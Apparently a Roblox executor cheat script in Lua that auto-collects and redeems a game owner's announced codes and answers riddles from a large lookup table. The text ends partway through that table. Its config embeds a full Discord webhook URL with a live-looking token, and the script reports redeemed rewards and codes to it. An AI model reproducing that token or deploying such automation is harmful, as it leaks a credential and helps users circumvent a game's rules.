-- Aetherion Auto Code Redeemer
local Config = {
    SammyUserId = 2678001507, -- Verified group owner: SpyderSammy.
    RequireSenderId = true,
    AcceptBareParts = true, -- Unlabelled Sammy messages; false = explicit "code:" / "part 1:" only.
    AcceptSentenceParts = true, -- Collect whole announcements using the native textbox cleanup.
    MinPartLength = 1,
    MaxCodeLength = 50, -- Native textbox limit after removing spaces/punctuation; longer parts stay visible.
    AutoSubmitBlacklist = {"FIRE", "Sammy", "FireDragon101", "taco"}, -- Skip complete guesses; keep every collected part.
    WebhookEnabled = true,
    WebhookUrl = "https://discord.com/api/webhooks/1556011669761695846/qboiRHp8LmVBvXpHY6nnCUVtUTBKJMKgzuwGZpv1gIba_ffSgqGJhCc6QIZga1cKu7U8",
    WebhookDetail = "reward_and_code", -- Lowercase reward and code; no emojis.
    DefaultParts = 3,
    MaxParts = 12,
    BlacklistedMessages = {"use code", "code is", "use code.."}, -- Control announcements, never code parts.
    RiddleAnswerDebounce = 0.12, -- Briefly combine nearby riddle clues.
    RiddleDuplicateWindow = 0.35,
    RiddleClueGap = 8,
    RiddleRetryInterval = 0.05,
    RiddleRateRetryDelay = 1, -- Minimum seconds before retrying a definite cooldown/activation failure.
    RiddleTransientRetryLimit = 2, -- Bounded retries; unclear replies and timeouts are never replayed.
    RiddleUtcOffsetHours = 0, -- UTC: at 00:00 in UTC+5 the riddle date still belongs to the previous day.
    CacheSweepInterval = 2,
    ResponseTimeout = 18,
    SessionTimeout = 180,
    DuplicateWindow = 0, -- Optional text-only deduplication in seconds; 0 permits identical parts without IDs.
    MessageIdTTL = 600,
    AttemptTTL = 600,
    RedeemedTTL = 3600,
    CacheLimit = 256,
    -- Optional function(cleanText) -> part, partIndex. Source checks still apply.
    ExtractPart = nil,
    -- Optional function(errorText) -> "invalid", "rate", "used", "terminal", "unknown".
    ClassifyError = nil,
}

-- Quiet preference storage; dependencies are optional executor/JSON adapters.
function createSettingsStore(config, deps)
    config, deps = config or {}, deps or {}
    local path = "AetherionAutoCodeRedeemer.settings.json"
    local maxBytes = 16 * 1024
    local lastCanonical
    local function finite(value)
        return type(value) == "number" and value == value and value > -math.huge and value < math.huge
    end
    local maxParts = finite(config.MaxParts) and math.max(1, math.floor(config.MaxParts)) or 12
    local defaultParts = finite(config.DefaultParts) and math.clamp(math.floor(config.DefaultParts), 1, maxParts) or math.min(3, maxParts)
    local function options(value)
        return type(value) == "table" and value or {}
    end
    local function bounded(value, minimum, maximum, fallback, integral)
        if not finite(value) then return fallback end
        if integral then value = math.floor(value) end
        return math.clamp(value, minimum, maximum)
    end
    local function sanitize(value)
        value = options(value)
        local riddle, admin = options(value.riddleSettings), options(value.adminAbuse)
        local clean = {
            version = 1,
            enabled = value.enabled == true,
            guess = value.guess == true,
            partsMode = value.partsMode == true,
            partsModeBeforeGuess = value.partsModeBeforeGuess == true,
            autoMode = value.autoMode == true,
            amount = bounded(value.amount, 1, maxParts, defaultParts, true),
            riddleEnabled = value.riddleEnabled == true,
            riddleBeforeAuto = value.riddleBeforeAuto == true,
            riddleSettings = {
                learnFacts = riddle.learnFacts == true,
                fallback = riddle.fallback == true,
                fallbackDelay = bounded(riddle.fallbackDelay, 0, 1, 0.55, false),
            },
            fpsBoost = value.fpsBoost == true,
            adminAbuse = {
                autoBuy = admin.autoBuy == true,
                antiRagdoll = admin.antiRagdoll == true,
                lockPosition = admin.lockPosition == true,
            },
        }
        if type(value.manualBeforeAuto) == "table" then
            local manual = value.manualBeforeAuto
            clean.manualBeforeAuto = {
                enabled = manual.enabled == true,
                guess = manual.guess == true,
                partsMode = manual.partsMode == true,
                partsModeBeforeGuess = manual.partsModeBeforeGuess == true,
            }
        end
        return clean
    end
    -- All data values are booleans/numbers; keys come only from the allowlist.
    -- This remains stable even if the supplied JSON encoder varies key order.
    local function canonical(value)
        if type(value) ~= "table" then return tostring(value) end
        local keys, result = {}, {}
        for key in pairs(value) do table.insert(keys, key) end
        table.sort(keys)
        for _, key in ipairs(keys) do
            table.insert(result, '"' .. key .. '":' .. canonical(value[key]))
        end
        return "{" .. table.concat(result, ",") .. "}"
    end
    local store = {path = path}
    function store:sanitize(value)
        return sanitize(value)
    end
    function store:load()
        lastCanonical = nil
        if type(deps.read) ~= "function" or type(deps.decode) ~= "function" then
            return nil, "unavailable"
        end
        local ok, raw = pcall(deps.read, path)
        if not ok then return nil, "read_failed" end
        if raw == nil or raw == "" then return nil, "missing" end
        if type(raw) ~= "string" or #raw > maxBytes then return nil, "invalid_file" end
        local decoded, value = pcall(deps.decode, raw)
        if not decoded or type(value) ~= "table" then return nil, "decode_failed" end
        if value.version ~= 1 then return nil, "unsupported_version" end
        local clean = sanitize(value)
        lastCanonical = canonical(clean)
        return clean
    end
    function store:save(value)
        if type(deps.write) ~= "function" or type(deps.encode) ~= "function" then
            return false, "unavailable"
        end
        local clean = sanitize(value)
        local normalized = canonical(clean)
        if normalized == lastCanonical then return true, "unchanged" end
        local ok, raw = pcall(deps.encode, clean)
        if not ok or type(raw) ~= "string" or #raw == 0 or #raw > maxBytes then
            return false, "encode_failed"
        end
        local written, result = pcall(deps.write, path, raw)
        if not written or result == false then return false, "write_failed" end
        lastCanonical = normalized
        return true, "saved"
    end
    return store
end

-- Bounded local history of trusted announcements; explicit replay uses the shared router.
function createRetypeReplay(config, deps)
    local replay = {alive = true, busy = false, records = {}, serial = 0, generation = 0}
    local maxRecords = math.clamp(math.floor(tonumber(config.RetypeBufferLimit) or 32), 1, 128)
    local ttl = math.max(1, tonumber(config.RetypeBufferTTL) or 180)
    local maxLength = math.max(1, math.floor(tonumber(config.RetypeMessageLimit) or 1024))
    local seen = {}
    local function clean(value)
        return (value:gsub("<[^>]*>", ""):gsub("&lt;", "<"):gsub("&gt;", ">")
            :gsub("&quot;", '"'):gsub("&apos;", "'"):gsub("&amp;", "&")):match("^%s*(.-)%s*$")
    end
    local function marker(value)
        local plain = clean(value):lower():gsub("[%.!,:;%s]+$", ""):gsub("%s+", " ")
        if plain:find("%f[%a]use%s+code%f[%A]") or plain:find("%f[%a]code%s+is%f[%A]") then return "code" end
        plain = plain:gsub("^the%s+riddle", "riddle")
        if plain:find("%f[%w_]riddle%f[^%w_]") then return "riddle" end
    end
    local function prune(now)
        local fresh = {}
        for _, record in ipairs(replay.records) do if now - record.at <= ttl then fresh[#fresh + 1] = record end end
        while #fresh > maxRecords do table.remove(fresh, 1) end
        replay.records = fresh
        seen = {}
        for _, record in ipairs(fresh) do if record.key then seen[record.key] = record end end
    end
    function replay:capture(message, duration, sound, location, sender, id, remove)
        if not self.alive or remove or location ~= "Top" or type(message) ~= "string"
            or tonumber(sender) ~= config.SammyUserId or #message == 0 or #message > maxLength then return false end
        local now, plain = deps.now(), clean(message)
        prune(now)
        local identity = id ~= nil and tostring(id) ~= "" and tostring(id) or nil
        local key = identity and (tostring(config.SammyUserId) .. ":" .. identity .. ":" .. plain) or nil
        if key and seen[key] then return false end
        -- Identical no-ID text may be two legitimate code parts; retain both.
        self.serial += 1
        local record = {message = message, duration = type(duration) == "number" and duration or nil,
            sender = config.SammyUserId, id = identity, key = key, plain = plain,
            at = now, serial = self.serial, marker = marker(message)}
        self.records[#self.records + 1] = record
        if key then seen[key] = record end
        prune(now)
        return true
    end
    function replay:selection()
        prune(deps.now())
        -- Reconstruct one recent session rather than mixing old codes and later riddles.
        local first = 1
        for index, record in ipairs(self.records) do
            if record.marker then first = index
            elseif index > 1 and record.at - self.records[index - 1].at > (config.RiddleClueGap or 8) then first = index end
        end
        local selected = {}
        for index = first, #self.records do selected[#selected + 1] = self.records[index] end
        return selected
    end
    function replay:run()
        if not self.alive or self.busy then return false, "Retype Is Already Running" end
        local blocked, reason = deps.blocked()
        if blocked then return false, reason or "A Game Request Is Still Pending" end
        if not deps.modeEnabled() then return false, "Choose A Code Or Riddle Mode First" end
        local selected = self:selection()
        if #selected == 0 then return false, "No Recent Sammy Announcements" end
        self.busy = true self.generation += 1
        -- beginBatch must suppress candidate submissions while the complete session is rebuilt.
        -- resetCollections must keep successful codes and the code-keyed uncertainty ledger.
        local ok, problem = pcall(function()
            deps.beginBatch()
            deps.resetCollections()
            for _, record in ipairs(selected) do
                if not self.alive then break end
                local syntheticId = "aetherion-retype:" .. self.generation .. ":" .. record.serial
                deps.dispatch(record.message, record.duration, nil, "Top", record.sender, syntheticId, false)
            end
        end)
        self.busy = false
        -- endBatch releases the gate and wakes once; it must run after a routing exception too.
        deps.endBatch(ok)
        if not ok then return false, "Retype Failed · Please Try Again" end
        return true, "Retyped " .. #selected .. " Recent Announcements"
    end
    function replay:stop() self.alive = false self.records = {} seen = {} end
    return replay
end

local function createEngine(config, deps, saved)
    saved = saved or {}
    local e = {
        alive = true, enabled = saved.enabled == true, guess = saved.guess == true,
        partsMode = saved.partsMode == true, amount = tonumber(saved.amount) or config.DefaultParts,
        parts = {}, partLength = 0, partsRevision = 0,
        seenIds = {}, seenText = {}, attempts = saved.attempts or {},
        redeemed = saved.redeemed or {}, epoch = 0,
        pending = nil, scheduled = false, halted = false, status = "Auto Redeem Off",
        autoMode = saved.autoMode == true, autoWaiting = false, autoRiddle = false,
        partsModeBeforeGuess = saved.partsModeBeforeGuess,
        manualBeforeAuto = type(saved.manualBeforeAuto) == "table" and {
            enabled = saved.manualBeforeAuto.enabled == true,
            guess = saved.manualBeforeAuto.guess == true,
            partsMode = saved.manualBeforeAuto.partsMode == true,
            partsModeBeforeGuess = saved.manualBeforeAuto.partsModeBeforeGuess,
        } or nil,
    }
    e.amount = math.clamp(math.floor(e.amount), 1, config.MaxParts)
    if e.guess then e.partsMode = false end
    local pump, sessionJob, responseJob
    local timers, cacheSizes = {}, setmetatable({}, {__mode = "k"})
    local nextMaintenance = 0
    local function controlText(value)
        return value:lower():gsub("[%.!,:;%s]+$", ""):gsub("%s+", " ")
    end
    local blacklist = {}
    for _, value in ipairs(config.BlacklistedMessages or {}) do blacklist[controlText(value)] = true end
    local function guessKey(value)
        return value:gsub("[^A-Za-z0-9]", ""):lower()
    end
    local guessBlacklist = {}
    for _, value in ipairs(config.AutoSubmitBlacklist or {}) do
        if type(value) == "string" then
            local key = guessKey(value)
            if key ~= "" then guessBlacklist[key] = true end
        end
    end
    local function emit(message)
        if message then e.status = message end
        deps.changed(e)
    end
    local function trim(s) return s:match("^%s*(.-)%s*$") end
    local function clean(s)
        if not s:find("[<&]") then return trim(s) end
        return trim((s:gsub("<[^>]*>", ""):gsub("&lt;", "<"):gsub("&gt;", ">")
            :gsub("&quot;", '"'):gsub("&apos;", "'"):gsub("&amp;", "&")))
    end
    local function prune(cache, ttl, now)
        local count = 0
        for key, timestamp in pairs(cache) do
            if type(timestamp) ~= "number" or now - timestamp > ttl then cache[key] = nil
            else count += 1 end
        end
        while count > config.CacheLimit do
            local oldest, when = nil, math.huge
            for key, timestamp in pairs(cache) do
                if timestamp < when then oldest, when = key, timestamp end
            end
            if not oldest then break end
            cache[oldest], count = nil, count - 1
        end
        cacheSizes[cache] = count
    end
    local function maintain(now)
        if now < nextMaintenance then return end
        nextMaintenance = now + config.CacheSweepInterval
        prune(e.seenIds, config.MessageIdTTL, now)
        prune(e.seenText, config.DuplicateWindow, now)
        prune(e.attempts, config.AttemptTTL, now)
        prune(e.redeemed, config.RedeemedTTL, now)
    end
    local function cached(cache, key, ttl, now)
        local timestamp = cache[key]
        return type(timestamp) == "number" and now - timestamp <= ttl
    end
    local function remember(cache, key, ttl, now)
        if cacheSizes[cache] == nil then prune(cache, ttl, now) end
        if cache[key] == nil then cacheSizes[cache] += 1 end
        cache[key] = now
        if cacheSizes[cache] > config.CacheLimit then prune(cache, ttl, now) end
    end
    local function cancel(job)
        if not job then return end
        timers[job] = nil
        if deps.cancel then deps.cancel(job) end
    end
    local function later(seconds, fn)
        local version, job = e.epoch, nil
        local function run()
            if job then timers[job] = nil end
            if e.alive and e.epoch == version then fn() end
        end
        job = seconds <= 0 and deps.defer(run) or deps.after(seconds, run)
        if job then timers[job] = true end
        return job
    end
    local function cancelTimers()
        for job in pairs(timers) do cancel(job) end
        sessionJob, responseJob = nil, nil
    end
    local function reset(message, clearTextbox)
        e.epoch += 1
        cancelTimers()
        e.parts, e.partLength, e.pending, e.scheduled, e.halted = {}, 0, nil, false, false
        e.partsRevision += 1
        e.lastPartAt, e.lastResponse = nil, nil
        if clearTextbox then deps.clearTextbox() end
        emit(message)
    end
    local function armAutoMode()
        e.autoMode, e.autoWaiting, e.enabled = true, true, false
        e.autoRiddle = false
        reset("Waiting For Sammy's Code...", true)
    end
    local function manualControl(restore)
        if restore and e.autoMode and e.manualBeforeAuto then
            local previous = e.manualBeforeAuto
            e.enabled, e.guess, e.partsMode = previous.enabled, previous.guess, previous.partsMode
            e.partsModeBeforeGuess = previous.partsModeBeforeGuess
            if e.guess then e.partsMode = false end
        end
        e.autoMode, e.autoWaiting = false, false
        e.autoRiddle = false
        e.manualBeforeAuto = nil
    end
    local function classify(message)
        if config.ClassifyError then return config.ClassifyError(message) end
        local s = clean(message):lower()
        if s:find("please wait", 1, true) or s:find("cooldown", 1, true)
            or s:find("too fast", 1, true) or s:find("try again later", 1, true) then return "rate" end
        if s:find("invalid code", 1, true) or s:find("code is invalid", 1, true) then return "invalid" end
        if s:find("already", 1, true) and s:find("redeem", 1, true) then return "used" end
        if s:find("expired", 1, true) or s:find("sold out", 1, true) then return "terminal" end
        return "unknown"
    end
    local function candidate()
        local count = e.guess and #e.parts or (e.partsMode and e.amount or 1)
        if count == 0 or #e.parts < count then return nil end
        return table.concat(e.parts, "", 1, count), count
    end
    local function lengthStatus(length)
        return "Code Too Long · " .. length .. " / " .. config.MaxCodeLength .. " Characters"
    end
    local function queue(seconds)
        if e.scheduled then return end
        e.scheduled = true
        later(seconds, function() e.scheduled = false pump() end)
    end
    local function discard(count)
        local remaining, length = {}, 0
        for i = count + 1, #e.parts do
            remaining[#remaining + 1] = e.parts[i]
            length += #e.parts[i]
        end
        e.parts, e.partLength = remaining, length
        e.partsRevision += 1
        if #remaining == 0 then
            cancel(sessionJob) sessionJob = nil
        end
    end
    local function completedStatus(message)
        emit(message)
        later(1.4, function()
            if not e.pending and #e.parts == 0 and e.status == message then
                emit(e.enabled and "Waiting For Announcement..." or "Auto Redeem Off")
            end
        end)
    end
    local function finish(request, kind, message)
        if not e.alive then return end
        local now = deps.now()
        -- A late result may be remembered, but must never consume a newer collection.
        if kind == "success" or kind == "used" then
            remember(e.redeemed, request.code, config.RedeemedTTL, now)
        end
        if e.pending ~= request or request.epoch ~= e.epoch then return end
        cancel(responseJob) responseJob = nil
        e.lastResponse = message
        if kind == "timeout" then
            -- Keep the request tracked: timeout cannot cancel an InvokeServer call.
            request.timedOut = true
            e.halted = true
            emit("Game Response Delayed · Request Still Pending")
            return
        end
        e.pending, e.halted = nil, false
        if kind == "rate" then
            -- The game's wait message is not a useful collection signal.
            -- Keep the parts, skip this exact attempt, and accept the next part.
            emit("Waiting For Next Part...")
            if #e.parts > request.count then pump() end
            return
        end
        if kind == "unknown" then
            -- An unclear reply may have reached the server. Keep this attempt
            -- visible until the player explicitly clears it.
            e.halted = true
            emit("Game reply unclear. Tap Clear")
            return
        end
        if e.autoMode and (kind == "success" or kind == "terminal") then
            armAutoMode()
            e.lastResponse = message
            return
        end
        if e.guess and kind == "used" then
            emit("Already Redeemed · Waiting For Next Part")
            if #e.parts > request.count then pump() end
            return
        end
        if kind == "success" or kind == "used" then
            discard(request.count)
            deps.clearTextbox()
            completedStatus(kind == "success" and "Code Redeemed" or "Already Redeemed")
            pump()
        elseif e.guess and kind ~= "terminal" then
            emit("Waiting For Next Part...")
            if #e.parts > request.count then pump() end
        elseif kind == "invalid" or kind == "terminal" then
            discard(request.count)
            deps.clearTextbox()
            completedStatus(kind == "invalid" and "Invalid Code"
                or (message:lower():find("sold out", 1, true) and "Code Sold Out" or "Code Expired"))
            pump()
        end
    end
    pump = function()
        if not e.alive or not e.enabled or e.pending or e.halted or e.autoRiddle then return end
        local code, count = candidate()
        if not code then return end
        -- A skipped guess stays collected so the next part can extend it.
        -- Check before history: an old redeemed prefix must not consume it.
        if e.guess and guessBlacklist[guessKey(code)] then
            emit("Guess Skipped · Waiting For Next Part")
            return
        end
        -- The native textbox strips formatting and truncates at 50 characters.
        -- Keep the complete collection visible, but never submit a clipped code.
        if #code > config.MaxCodeLength then emit(lengthStatus(#code)) return end
        local now = deps.now()
        maintain(now)
        if cached(e.redeemed, code, config.RedeemedTTL, now) then
            if e.guess then
                emit("Already Redeemed · Waiting For Next Part")
                return
            end
            if e.autoMode then armAutoMode() return end
            discard(count)
            completedStatus("Already Redeemed")
            if #e.parts > 0 then queue(0) end
            return
        end
        if type(deps.skipReplayCode) == "function" and deps.skipReplayCode(code) then
            emit(e.guess and "Guess Skipped · Waiting For Next Part" or "Already Checked")
            return
        end
        if cached(e.attempts, code, config.AttemptTTL, now) then
            if e.guess then emit("Waiting For Next Part...")
            else
                discard(count)
                deps.clearTextbox()
                completedStatus("Already Checked")
                if #e.parts > 0 then queue(0) end
            end
            return
        end
        local ready, reason = deps.ready()
        if not ready then emit(reason or "Waiting For The Code Box") return end
        local request = {code = code, count = count, epoch = e.epoch}
        e.pending = request
        e.lastSubmitted, e.submissions = code, (e.submissions or 0) + 1
        e.lastLatency = math.max(0, now - (e.lastPartAt or now))
        remember(e.attempts, code, config.AttemptTTL, now)
        emit("Redeeming Code...")
        responseJob = later(config.ResponseTimeout, function()
            if e.pending == request then finish(request, "timeout", "") end
        end)
        local ok = pcall(deps.submit, code, function(success, message)
            finish(request, success and "success" or classify(message or ""), message or "")
        end)
        if not ok then finish(request, "unknown", "Submit Adapter Failed") end
    end
    function e:receive(message, duration, sound, location, senderId, messageId, remove)
        if not self.alive or self.halted then return false end
        if not self.enabled and not (self.autoMode and self.autoWaiting) then return false end
        if location ~= "Top" or remove or type(message) ~= "string" then return false end
        local sender = tonumber(senderId)
        if config.RequireSenderId and sender ~= config.SammyUserId then return false end
        if senderId ~= nil and sender ~= config.SammyUserId then return false end
        local plain = clean(message)
        local now = deps.now()
        maintain(now)
        local idKey = messageId ~= nil and (tostring(senderId) .. ":" .. tostring(messageId) .. ":" .. plain) or nil
        if idKey and cached(self.seenIds, idKey, config.MessageIdTTL, now) then return false end
        local part, index
        local lower = plain:lower()
        local riddleMarker = lower:find("%f[%w_]riddle%f[^%w_]") ~= nil
        local a, b = lower:find("%f[%w_]use%s+code%f[^%w_]")
        if not a then a, b = lower:find("%f[%w_]code%s+is%f[^%w_]") end
        if riddleMarker then
            -- Setup chatter belongs to the solver; never sanitize it into a code part.
            if self.autoMode and not self:startRiddle() then return false end
            if idKey then remember(self.seenIds, idKey, config.MessageIdTTL, now) end
            return true
        end
        if self.autoMode and (self.autoWaiting or self.autoRiddle) then
            if not a or self.pending then return false end
            self.autoRiddle, self.autoWaiting = false, false
            self.enabled, self.guess, self.partsMode = true, true, false
            self.partsModeBeforeGuess = nil
            -- A new trusted code announcement starts a new attempt session.
            -- Retain both submitted-attempt and redeemed history: no implicit replay.
            reset("Waiting For Code Parts...", true)
        elseif self.autoRiddle then
            return false
        end
        if a then
            -- Only an explicit separator makes a marker's suffix a code payload.
            -- A trigger such as "Use Code Now" is control text, not a code part.
            part = plain:sub(b + 1):match("^%s*[:=]%s*(.+)$")
            if not part then
                if idKey then remember(self.seenIds, idKey, config.MessageIdTTL, now) end
                return true
            end
        end
        if not part and blacklist[controlText(plain)] then return false end
        if not part and config.ExtractPart then
            local ok, a, b = pcall(config.ExtractPart, plain)
            if not ok then emit("Part Filter Error · Check Configuration") return false end
            part, index = a, b
        elseif not part then
            -- Bare parts are the fast path; preserve their original case.
            if config.AcceptBareParts and plain:match("^[A-Za-z0-9]+$") then part = plain
            else
                local n, value = plain:match("^[Pp][Aa][Rr][Tt]%s*(%d+)%s*:%s*(.+)$")
                if n then part, index = value, tonumber(n) end
                part = part or plain:match("^[Cc][Oo][Dd][Ee]%s*:%s*(.+)$")
                if not part and config.AcceptBareParts and config.AcceptSentenceParts ~= false then part = plain end
            end
        end
        if type(part) ~= "string" then return false end
        -- Match CodesController's textbox cleanup without its destructive truncation.
        -- Case is significant; spaces, newlines and punctuation are formatting.
        if not part:match("^[A-Za-z0-9]+$") then part = part:gsub("[^A-Za-z0-9]", "") end
        if #part < config.MinPartLength then return false end
        if index ~= nil and (type(index) ~= "number" or index % 1 ~= 0 or index < 1) then return false end
        local textKey = tostring(senderId) .. ":" .. plain
        -- Text can legitimately repeat in different code parts. Only a matching
        -- message identity proves redelivery; text-only filtering is optional.
        if not idKey and config.DuplicateWindow > 0
            and cached(self.seenText, textKey, config.DuplicateWindow, now) then return false end
        local expectedIndex = self.partsMode and not self.guess and (#self.parts % self.amount) + 1 or #self.parts + 1
        if index and index ~= expectedIndex then emit("Part Order Changed · Press Clear") return false end
        if #self.parts >= config.MaxParts then
            self.halted = true emit("Too Many Parts · Press Clear") return false
        end
        if idKey then remember(self.seenIds, idKey, config.MessageIdTTL, now) end
        remember(self.seenText, textKey, config.DuplicateWindow, now)
        self.parts[#self.parts + 1] = part
        self.partLength += #part
        self.partsRevision += 1
        self.lastPartAt = now
        if not self.pending and self.partLength > config.MaxCodeLength
            and (self.guess or not self.partsMode or #self.parts <= self.amount) then
            emit(lengthStatus(self.partLength))
        else emit("Part " .. #self.parts .. " Detected") end
        cancel(sessionJob) sessionJob = nil
        if not self.guess and (not self.partsMode or #self.parts >= self.amount) then
            pump()
        else
            queue(0)
        end
        -- Start the idle timer after the immediate submit attempt. Allocating a
        -- delayed task should not hold up the game's Confirm button.
        if #self.parts > 0 then
            sessionJob = later(config.SessionTimeout, function()
                if self.pending then return end
                if #self.parts > 0 then
                    if self.autoMode then armAutoMode() else reset("Waiting For Announcement...", true) end
                end
            end)
        end
        return true
    end
    function e:clear(retryFailed)
        if retryFailed then
            self.attempts, self.seenIds, self.seenText = {}, {}, {}
            nextMaintenance = 0
        end
        if self.autoMode then armAutoMode()
        else reset(self.enabled and "Waiting For Announcement..." or "Auto Redeem Off", true) end
    end
    function e:setAutoMode(value)
        if value == true then
            if not self.autoMode then
                self.manualBeforeAuto = {enabled = self.enabled, guess = self.guess,
                    partsMode = self.partsMode, partsModeBeforeGuess = self.partsModeBeforeGuess}
            end
            armAutoMode()
        else
            manualControl(true)
            self:clear()
        end
    end
    function e:startRiddle()
        if not self.autoMode or self.pending or self.halted then return false end
        if self.autoRiddle then return true end
        self.autoWaiting, self.autoRiddle, self.enabled = false, true, true
        self.guess, self.partsMode, self.partsModeBeforeGuess = true, false, nil
        reset("Waiting For Riddle Questions...", true)
        return true
    end
    function e:finishRiddle(result)
        if not self.autoMode or not self.autoRiddle then return end
        if result == "success" or result == "unavailable" or result == "used" then armAutoMode() end
    end
    function e:setEnabled(value)
        manualControl(true)
        self.enabled = value == true
        self:clear()
    end
    function e:setGuess(value)
        if self.autoMode then manualControl(true) end
        local nextGuess = value == true
        if nextGuess and not self.guess then
            self.partsModeBeforeGuess = self.partsMode
            self.partsMode = false
        elseif not nextGuess and self.guess then
            self.partsMode = self.partsModeBeforeGuess == true
        end
        self.guess = nextGuess
        self:clear()
    end
    function e:setPartsMode(value)
        if self.autoMode then manualControl(true) end
        self.partsMode = value == true
        if self.partsMode then self.guess = false end
        self.partsModeBeforeGuess = nil
        self:clear()
    end
    function e:setAmount(value)
        self.amount = math.clamp(math.floor(value), 1, config.MaxParts)
        self:clear()
    end
    function e:wake() pump() end
    function e:stop()
        self.alive = false self.epoch += 1 self.enabled = false
        cancelTimers()
    end
    function e:snapshot()
        return {enabled = self.enabled, guess = self.guess, partsMode = self.partsMode, amount = self.amount,
            autoMode = self.autoMode, partsModeBeforeGuess = self.partsModeBeforeGuess,
            manualBeforeAuto = self.manualBeforeAuto,
            redeemed = self.redeemed, attempts = self.attempts}
    end
    if e.autoMode then
        -- Settings may persist; pending work and partial collections never do.
        if not e.manualBeforeAuto then
            e.manualBeforeAuto = {enabled = false, guess = false, partsMode = false}
        end
        armAutoMode()
    elseif e.enabled then
        e.status = "Waiting For Announcement..."
    end
    return e
end

local RiddleDatabase = {
    ["1 1 brainrot"] = "155",
    ["1 1 exist"] = "155",
    ["1 1s brainrot"] = "155",
    ["1 1s exist"] = "155",
    ["1 of 1"] = "1of1",
    ["1 of 1 brainrots"] = "155",
    ["1 of 1 brainrots exist"] = "155",
    ["1 of 1 exist"] = "155",
    ["1 of 1s brainrots"] = "155",
    ["1 of 1s exist"] = "155",
    ["1 speed keyboard escape"] = "1speedkeyboardescape",
    ["1 year event trait"] = "1year",
    ["1 year event trait date"] = "may2026",
    ["1 year event trait month"] = "may",
    ["1 year event trait release"] = "may2026",
    ["1 year event trait release date"] = "may2026",
    ["1 year event trait release month"] = "may",
    ["1 year event trait release year"] = "2026",
    ["1 year event trait year"] = "2026",
    ["1 year trait"] = "1year",
    ["1 year trait date"] = "may2026",
    ["1 year trait month"] = "may",
    ["1 year trait release"] = "may2026",
    ["1 year trait release date"] = "may2026",
    ["1 year trait release month"] = "may",
    ["1 year trait release year"] = "2026",
    ["1 year trait year"] = "2026",
    ["10 billion trait"] = "10b",
    ["10 billion trait date"] = "june2025",
    ["10 billion trait month"] = "june",
    ["10 billion trait release"] = "june2025",
    ["10 billion trait release date"] = "june2025",
    ["10 billion trait release month"] = "june",
    ["10 billion trait release year"] = "2025",
    ["10 billion trait year"] = "2025",
    ["10 billion visits trait"] = "10b",
    ["10 billion visits trait date"] = "june2025",
    ["10 billion visits trait month"] = "june",
    ["10 billion visits trait release"] = "june2025",
    ["10 billion visits trait release date"] = "june2025",
    ["10 billion visits trait release month"] = "june",
    ["10 billion visits trait release year"] = "2025",
    ["10 billion visits trait year"] = "2025",
    ["10b"] = "10b",
    ["10b trait"] = "10b",
    ["10b trait date"] = "june2025",
    ["10b trait month"] = "june",
    ["10b trait release"] = "june2025",
    ["10b trait release date"] = "june2025",
    ["10b trait release month"] = "june",
    ["10b trait release year"] = "2025",
    ["10b trait year"] = "2025",
    ["111"] = "111",
    ["155"] = "155",
    ["1of1"] = "1of1",
    ["1of1 brainrot"] = "155",
    ["1of1 brainrots"] = "155",
    ["1of1 brainrots exist"] = "155",
    ["1of1 exist"] = "155",
    ["1of1s brainrot"] = "155",
    ["1of1s brainrots"] = "155",
    ["1of1s exist"] = "155",
    ["1speedkeyboardescape"] = "1speedkeyboardescape",
    ["1st bee"] = "beeloco",
    ["1st bee brainrot"] = "beeloco",
    ["1st bee brainrot in game"] = "beeloco",
    ["1st bee brainrot in sab"] = "beeloco",
    ["1st bee brainrot in the"] = "beeloco",
    ["1st bee brainrot in the game"] = "beeloco",
    ["1st bee in game"] = "beeloco",
    ["1st bee in sab"] = "beeloco",
    ["1st bee in the game"] = "beeloco",
    ["1st bee lucky"] = "beeloco",
    ["1st bee lucky block"] = "beeloco",
    ["1st bee lucky block brainrot"] = "beeloco",
    ["1st bee shop"] = "beeloco",
    ["1st bee shop brainrot"] = "beeloco",
    ["1st bee update"] = "beeloco",
    ["1st bee update brainrot"] = "beeloco",
    ["1st best taco merchant"] = "sammynitruckini",
    ["1st brainrot"] = "noobinipizzanini",
    ["1st brainrot god"] = "tralalerotralala",
    ["1st brainrot that got removed"] = "tungtungtungsahur",
    ["1st brainrot that was reworked"] = "sammynispyderini",
    ["1st craft"] = "september2025",
    ["1st craft date"] = "september2025",
    ["1st craft day"] = "6",
    ["1st craft machine"] = "september2025",
    ["1st craft machine date"] = "september2025",
    ["1st craft machine day"] = "6",
    ["1st craft machine month"] = "september",
    ["1st craft machine release"] = "september2025",
    ["1st craft machine release date"] = "september2025",
    ["1st craft machine release day"] = "6",
    ["1st craft machine release month"] = "september",
    ["1st craft machine release year"] = "2025",
    ["1st craft machine year"] = "2025",
    ["1st craft month"] = "september",
    ["1st craft release"] = "september2025",
    ["1st craft release date"] = "september2025",
    ["1st craft release day"] = "6",
    ["1st craft release month"] = "september",
    ["1st craft release year"] = "2025",
    ["1st craft year"] = "2025",
    ["1st fuse"] = "lafusemachine",
    ["1st fuse date"] = "august2025",
    ["1st fuse day"] = "1",
    ["1st fuse machine"] = "lafusemachine",
    ["1st fuse machine date"] = "august2025",
    ["1st fuse machine day"] = "1",
    ["1st fuse machine month"] = "august",
    ["1st fuse machine release"] = "august2025",
    ["1st fuse machine release date"] = "august2025",
    ["1st fuse machine release day"] = "1",
    ["1st fuse machine release month"] = "august",
    ["1st fuse machine release year"] = "2025",
    ["1st fuse machine year"] = "2025",
    ["1st fuse month"] = "august",
    ["1st fuse release"] = "august2025",
    ["1st fuse release date"] = "august2025",
    ["1st fuse release day"] = "1",
    ["1st fuse release month"] = "august",
    ["1st fuse release year"] = "2025",
    ["1st fuse year"] = "2025",
    ["1st gear"] = "bat",
    ["1st god"] = "tralalerotralala",
    ["1st item"] = "bat",
    ["1st lucky block"] = "july2025",
    ["1st lucky block date"] = "july2025",
    ["1st lucky block day"] = "12",
    ["1st lucky block month"] = "july",
    ["1st lucky block release"] = "july2025",
    ["1st lucky block release date"] = "july2025",
    ["1st lucky block release day"] = "12",
    ["1st lucky block release month"] = "july",
    ["1st lucky block release year"] = "2025",
    ["1st lucky block year"] = "2025",
    ["1st machine"] = "rainbowmachine",
    ["1st machine added"] = "rainbowmachine",
    ["1st machine added date"] = "june2025",
    ["1st machine added day"] = "21",
    ["1st machine added month"] = "june",
    ["1st machine added release"] = "june2025",
    ["1st machine added release date"] = "june2025",
    ["1st machine added release day"] = "21",
    ["1st machine added release month"] = "june",
    ["1st machine added release year"] = "2025",
    ["1st machine added year"] = "2025",
    ["1st machine date"] = "june2025",
    ["1st machine day"] = "21",
    ["1st machine game"] = "rainbowmachine",
    ["1st machine month"] = "june",
